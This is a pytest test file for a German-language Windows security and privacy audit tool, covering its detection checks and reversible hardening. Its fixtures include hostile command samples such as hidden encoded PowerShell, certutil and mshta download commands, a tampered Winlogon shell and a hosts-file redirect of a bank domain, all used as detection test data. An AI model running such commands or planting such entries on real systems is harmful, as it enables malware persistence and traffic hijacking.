import datetime as dt
import json

import pytest
from fakes import FakeSystem

from oewsec import checks, cli
from oewsec import knowledge as K
from oewsec.audit import run_audit
from oewsec.checks import Context
from oewsec.hardening import CATALOG_BY_ID, apply_fixes, list_backups, restore
from oewsec.model import PsChange
from oewsec.monitor import diff, heavy_snapshot, light_snapshot
from oewsec.report import to_html, to_json, to_text
from oewsec.system import HKCU, HKLM, Connection, Process, Signature

HOSTS = r"C:\Windows\System32\drivers\etc\hosts"
CONSENT = r"Software\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore"


def ft(d: dt.datetime) -> int:
    return int((d - dt.datetime(1601, 1, 1)).total_seconds() * 10_000_000)


def by_check(findings, prefix):
    return [f for f in findings if f.check.startswith(prefix)]


# --- Datenschutz-Katalog ----------------------------------------------------
def test_catalog_reports_open_and_done_settings():
    s = FakeSystem()
    s.add(HKCU, r"Software\Microsoft\Windows\CurrentVersion\AdvertisingInfo", "Enabled", 1)
    s.add(HKLM, r"SOFTWARE\Policies\Microsoft\Windows\DataCollection", "AllowTelemetry", 1)
    f = {x.check: x for x in checks.check_catalog(Context(s))}
    assert f["setting:advertising-id"].status == "warn"
    assert f["setting:advertising-id"].fix.id == "advertising-id"
    assert f["setting:telemetry"].status == "ok"  # 1 = nur erforderliche Daten
    assert f["setting:diagtrack"].status == "ok"  # Dienst existiert nicht
    assert f["setting:rdp"].status == "ok"  # nicht gesetzt = Windows-Standard aus
    s.add(HKLM, r"SYSTEM\CurrentControlSet\Control\Terminal Server", "fDenyTSConnections", 0)
    f = {x.check: x for x in checks.check_catalog(Context(s))}
    assert f["setting:rdp"].status == "risk"


def test_apply_and_restore_roundtrip(tmp_path):
    s = FakeSystem()
    s.add(HKCU, r"Software\Microsoft\Windows\CurrentVersion\AdvertisingInfo", "Enabled", 1)
    fixes = [CATALOG_BY_ID["advertising-id"], CATALOG_BY_ID["typing-data"], CATALOG_BY_ID["diagtrack"]]
    res = apply_fixes(s, fixes, directory=str(tmp_path))
    assert not res.errors
    assert s.reg_get(HKCU, r"Software\Microsoft\Windows\CurrentVersion\AdvertisingInfo", "Enabled") == 0
    assert s.reg_get(HKCU, r"Software\Microsoft\InputPersonalization", "RestrictImplicitTextCollection") == 1
    # Kein Dienstschlüssel für einen nicht vorhandenen Dienst anlegen
    assert not s.reg_key_exists(HKLM, r"SYSTEM\CurrentControlSet\Services\DiagTrack")
    data = json.loads(open(res.backup_file, encoding="utf-8").read())
    assert len(data["entries"]) == 4

    res2 = restore(s, res.backup_file)
    assert not res2.errors
    assert s.reg_get(HKCU, r"Software\Microsoft\Windows\CurrentVersion\AdvertisingInfo", "Enabled") == 1
    assert s.reg_get(HKCU, r"Software\Microsoft\InputPersonalization", "RestrictImplicitTextCollection") is None
    assert list_backups(s, str(tmp_path))[0].endswith(".restored.json")


def test_apply_skips_admin_fixes_without_admin(tmp_path):
    s = FakeSystem(admin=False)
    res = apply_fixes(s, [CATALOG_BY_ID["clipboard"]], directory=str(tmp_path))
    assert res.errors and "Administrator" in res.errors[0]
    assert s.reg_get(HKLM, r"SOFTWARE\Policies\Microsoft\Windows\System", "AllowClipboardHistory") is None


def test_ps_change_undo_recorded(tmp_path):
    s = FakeSystem()
    s.ps.append(("Get-NetFirewallProfile", [{"Name": "Public", "Enabled": False}, {"Name": "Private", "Enabled": True}]))
    [f] = checks.check_firewall(Context(s))
    assert f.status == "risk" and isinstance(f.fix.changes[0], PsChange)
    res = apply_fixes(s, [f.fix], directory=str(tmp_path))
    assert "Set-NetFirewallProfile -Profile Public -Enabled True" in s.ps_log[-1]
    restore(s, res.backup_file)
    assert "Set-NetFirewallProfile -Profile Public -Enabled False" in s.ps_log[-1]


# --- Kamera & Mikrofon -----------------------------------------------------
def test_camera_active_and_suspicious_user():
    now = dt.datetime(2026, 12, 13, 12, 0)
    s = FakeSystem()
    s.add(HKCU, CONSENT + r"\webcam\Microsoft.WindowsCamera_8wekyb3d8bbwe", "LastUsedTimeStart", ft(now - dt.timedelta(days=2)), "qword")
    s.add(HKCU, CONSENT + r"\webcam\Microsoft.WindowsCamera_8wekyb3d8bbwe", "LastUsedTimeStop", ft(now - dt.timedelta(days=2) + dt.timedelta(minutes=5)), "qword")
    spy = r"C:#Users#u#AppData#Local#Temp#svc.exe"
    s.add(HKCU, CONSENT + r"\webcam\NonPackaged" + "\\" + spy, "LastUsedTimeStart", ft(now - dt.timedelta(minutes=3)), "qword")
    s.add(HKCU, CONSENT + r"\webcam\NonPackaged" + "\\" + spy, "LastUsedTimeStop", 0, "qword")
    s.sigs[r"C:\Users\u\AppData\Local\Temp\svc.exe"] = Signature("NotSigned")
    f = {x.check: x for x in checks.check_devices(Context(s), now=now)}
    assert f["devices:webcam:active"].status == "warn"
    assert "svc.exe" in f["devices:webcam:active"].evidence[0]
    assert f["devices:webcam:suspicious"].status == "risk"
    assert f["devices:microphone:recent"].status == "ok"


# --- Autostart ---------------------------------------------------------------
def test_autostart_classification():
    s = FakeSystem()
    run = r"Software\Microsoft\Windows\CurrentVersion\Run"
    s.add(HKCU, run, "OneDrive", r'"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background', "sz")
    s.add(HKCU, run, "Updater", r"powershell.exe -w hidden -enc SQBFAFgA", "sz")
    s.add(HKCU, run, "Helper", r"%APPDATA%\helper\helper.exe --silent", "sz")
    s.sigs[r"C:\Users\u\AppData\Roaming\helper\helper.exe"] = Signature("NotSigned")
    s.add(HKLM, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", "Shell", "explorer.exe, evil.exe", "sz")
    out = checks.check_autostart(Context(s))
    titles = {f.title: f for f in out}
    assert titles["Verdächtiger Autostart: Updater"].status == "risk"
    helper = titles["Verdächtiger Autostart: Helper"]
    assert helper.status == "risk" and helper.fix.changes[0].value is None
    assert "OneDrive" in "".join(titles["Autostart-Programme (3 insgesamt)"].evidence)
    assert titles["Windows-Shell wurde verändert"].status == "risk"


def test_remove_autostart_fix_is_reversible(tmp_path):
    s = FakeSystem()
    run = r"Software\Microsoft\Windows\CurrentVersion\Run"
    s.add(HKCU, run, "Updater", r"powershell.exe -w hidden -enc SQBFAFgA", "sz")
    [f] = [x for x in checks.check_autostart(Context(s)) if x.fix]
    res = apply_fixes(s, [f.fix], directory=str(tmp_path))
    assert s.reg_get(HKCU, run, "Updater") is None
    restore(s, res.backup_file)
    assert s.reg_get(HKCU, run, "Updater").startswith("powershell")


def test_exe_from_command():
    assert K.exe_from_command(r'"C:\a b\x.exe" -y') == r"C:\a b\x.exe"
    assert K.exe_from_command(r"C:\Program Files\x\y.exe /s") == r"C:\Program Files\x\y.exe"
    assert K.exe_from_command(r"rundll32.exe C:\x.dll,Run") == "rundll32.exe"


def test_user_writable():
    assert K.is_user_writable(r"C:\Users\u\AppData\Local\x.exe")
    assert K.is_user_writable(r"C:\ProgramData\abc\x.exe")
    assert not K.is_user_writable(r"C:\ProgramData\Microsoft\Windows Defender\x.exe")
    assert not K.is_user_writable(r"C:\Program Files\x.exe")


# --- Fernzugriff / Spyware ---------------------------------------------------
def test_remote_and_spyware_detection():
    s = FakeSystem()
    s.procs = [Process(10, "AnyDesk.exe", r"C:\Program Files (x86)\AnyDesk\AnyDesk.exe"),
               Process(11, "explorer.exe", r"C:\Windows\explorer.exe")]
    s.add(HKLM, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\{X}", "DisplayName", "Spyrix Free Keylogger", "sz")
    f = {x.check: x for x in checks.check_remote_tools(Context(s))}
    assert f["remote:running:AnyDesk"].status == "warn"
    assert f["spy:installed:Spyrix"].status == "risk"


def test_unsigned_process_in_temp_is_risk():
    s = FakeSystem()
    s.procs = [Process(5, "a.exe", r"C:\Users\u\AppData\Local\Temp\a.exe")]
    s.sigs[r"C:\Users\u\AppData\Local\Temp\a.exe"] = Signature("NotSigned")
    [f] = checks.check_untrusted_processes(Context(s))
    assert f.status == "risk"


# --- Netzwerk ------------------------------------------------------------------
def test_network():
    s = FakeSystem()
    bad = r"C:\Users\u\AppData\Roaming\x\rat.exe"
    s.procs = [Process(1, "rat.exe", bad), Process(2, "svchost.exe", r"C:\Windows\System32\svchost.exe")]
    s.sigs[bad] = Signature("NotSigned")
    s.conns = [
        Connection("0.0.0.0", 4444, "0.0.0.0", 0, "Listen", 1),
        Connection("0.0.0.0", 135, "0.0.0.0", 0, "Listen", 2),
        Connection("192.168.1.5", 50000, "203.0.113.9", 443, "Established", 1),
        Connection("192.168.1.5", 50001, "192.168.1.1", 80, "Established", 2),
    ]
    f = {x.check: x for x in checks.check_network(Context(s))}
    assert f["net:listen-suspicious"].status == "warn"
    assert f["net:listen-userdir"].status == "risk"
    assert f["net:unsigned-outbound"].status == "risk"
    assert "203.0.113.9:443" in f["net:unsigned-outbound"].evidence[0]


def test_private_ip():
    assert K.is_private_or_local("172.20.1.1") and not K.is_private_or_local("172.32.1.1")
    assert not K.is_private_or_local("8.8.8.8")


# --- MITM ----------------------------------------------------------------------
def test_hosts_and_proxy_and_certs():
    s = FakeSystem()
    s.files[HOSTS] = "# kommentar\n127.0.0.1 localhost\n0.0.0.0 ads.example.com\n0.0.0.0 update.microsoft.com\n6.6.6.6 meinebank.de\n"
    f = {x.check: x for x in checks.check_hosts(Context(s))}
    assert f["mitm:hosts-protected"].status == "risk"
    assert f["mitm:hosts-redirect"].evidence == ["6.6.6.6 meinebank.de"]

    s.add(HKCU, r"Software\Microsoft\Windows\CurrentVersion\Internet Settings", "ProxyEnable", 1)
    s.add(HKCU, r"Software\Microsoft\Windows\CurrentVersion\Internet Settings", "ProxyServer", "10.0.0.9:8080", "sz")
    assert checks.check_proxy(Context(s))[0].status == "warn"

    s.add(HKCU, r"Software\Microsoft\SystemCertificates\Root\Certificates\ABCDEF")
    s.ps.append(("Cert:\\CurrentUser\\Root", [{"Thumbprint": "ABCDEF", "Subject": "CN=Evil Proxy"}]))
    [c] = checks.check_root_certs(Context(s))
    assert c.status == "warn" and "CN=Evil Proxy" in c.evidence[0]


def test_clean_hosts_ok():
    s = FakeSystem()
    s.files[HOSTS] = "127.0.0.1 localhost\n::1 localhost\n"
    assert checks.check_hosts(Context(s))[0].status == "ok"


# --- Schutzfunktionen -----------------------------------------------------------
def test_defender_off_and_exclusions():
    s = FakeSystem()
    s.ps.append(("Get-MpComputerStatus", [{"AMServiceEnabled": True, "AntivirusEnabled": True,
                                            "RealTimeProtectionEnabled": False, "AntivirusSignatureAge": 30,
                                            "IsTamperProtected": False}]))
    f = {x.check: x for x in checks.check_defender(Context(s))}
    assert f["defense:realtime"].status == "risk" and f["defense:realtime"].fix
    assert f["defense:signatures"].status == "warn"
    s.ps.append(("Get-MpPreference", [{"ExclusionPath": [r"C:\Users\u\AppData\Local\x"], "ExclusionProcess": None}]))
    [e] = checks.check_defender_exclusions(Context(s))
    assert e.status == "risk"


def test_third_party_av():
    s = FakeSystem()
    s.ps.append(("Get-MpComputerStatus", RuntimeError("not available")))
    s.ps.append(("SecurityCenter2", [{"displayName": "ESET Security"}]))
    [f] = checks.check_defender(Context(s))
    assert f.status == "ok"


# --- Gesamtablauf, Bericht, Wächter -----------------------------------------
def test_full_audit_and_reports():
    s = FakeSystem()
    s.files[HOSTS] = "127.0.0.1 localhost\n"
    s.ps.append(("Get-ScheduledTask", RuntimeError("Zugriff verweigert")))
    r = run_audit(s)
    assert r.findings
    assert any(f.status == "error" and "Geplante Aufgaben" in f.title for f in r.findings)
    assert json.loads(to_json(r))["findings"]
    assert "<html" in to_html(r)
    assert "Zusammenfassung" in to_text(r)


def test_monitor_diff_detects_changes():
    s = FakeSystem()
    s.files[HOSTS] = "127.0.0.1 localhost\n"
    old = light_snapshot(s)
    old.update(heavy_snapshot(s))
    s.add(HKCU, r"Software\Microsoft\Windows\CurrentVersion\Run", "Neu", r"C:\x.exe", "sz")
    s.add(HKCU, CONSENT + r"\microphone\NonPackaged\C:#x.exe", "LastUsedTimeStart", 5, "qword")
    s.add(HKCU, CONSENT + r"\microphone\NonPackaged\C:#x.exe", "LastUsedTimeStop", 0, "qword")
    s.files[HOSTS] += "1.2.3.4 bank.de\n"
    s.procs = [Process(3, "TeamViewer.exe", r"C:\Program Files\TeamViewer\TeamViewer.exe")]
    s.conns = [Connection("0.0.0.0", 5900, "0.0.0.0", 0, "Listen", 3)]
    new = light_snapshot(s)
    new.update(heavy_snapshot(s))
    titles = [e.title for e in diff(old, new)]
    assert "Neuer Autostart-Eintrag" in titles
    assert "Mikrofon wurde eingeschaltet" in titles
    assert "hosts-Datei wurde verändert" in titles
    assert "Fernwartungs-/Überwachungs-Programm gestartet" in titles
    assert "Neuer offener Netzwerk-Port" in titles
    assert diff(new, new) == []


def test_cli_audit_and_harden(tmp_path, capsys, monkeypatch):
    s = FakeSystem()
    s.files[HOSTS] = "127.0.0.1 localhost\n"
    s.environ["LOCALAPPDATA"] = str(tmp_path)
    out_json = tmp_path / "r.json"
    assert cli.main(["audit", "-q", "--json", str(out_json)], system=s) == 0
    assert json.loads(out_json.read_text(encoding="utf-8"))["findings"]
    assert cli.main(["harden", "--recommended", "-y"], system=s) == 0
    assert s.reg_get(HKCU, r"Software\Microsoft\Windows\CurrentVersion\AdvertisingInfo", "Enabled") == 0
    assert cli.main(["restore"], system=s) == 0
    assert s.reg_get(HKCU, r"Software\Microsoft\Windows\CurrentVersion\AdvertisingInfo", "Enabled") is None


def test_cli_refuses_non_windows(capsys):
    from oewsec.system import System

    assert cli.main(["audit"], system=System()) == 3


@pytest.mark.parametrize("cmd,reason", [
    ("powershell -nop -w hidden -c iex", "versteckt"),
    ("mshta https://x.y/a.hta", "mshta"),
    ("certutil -urlcache -f http://x/a.exe a.exe", "certutil"),
])
def test_suspicious_commands(cmd, reason):
    assert reason in K.suspicious_command(cmd)
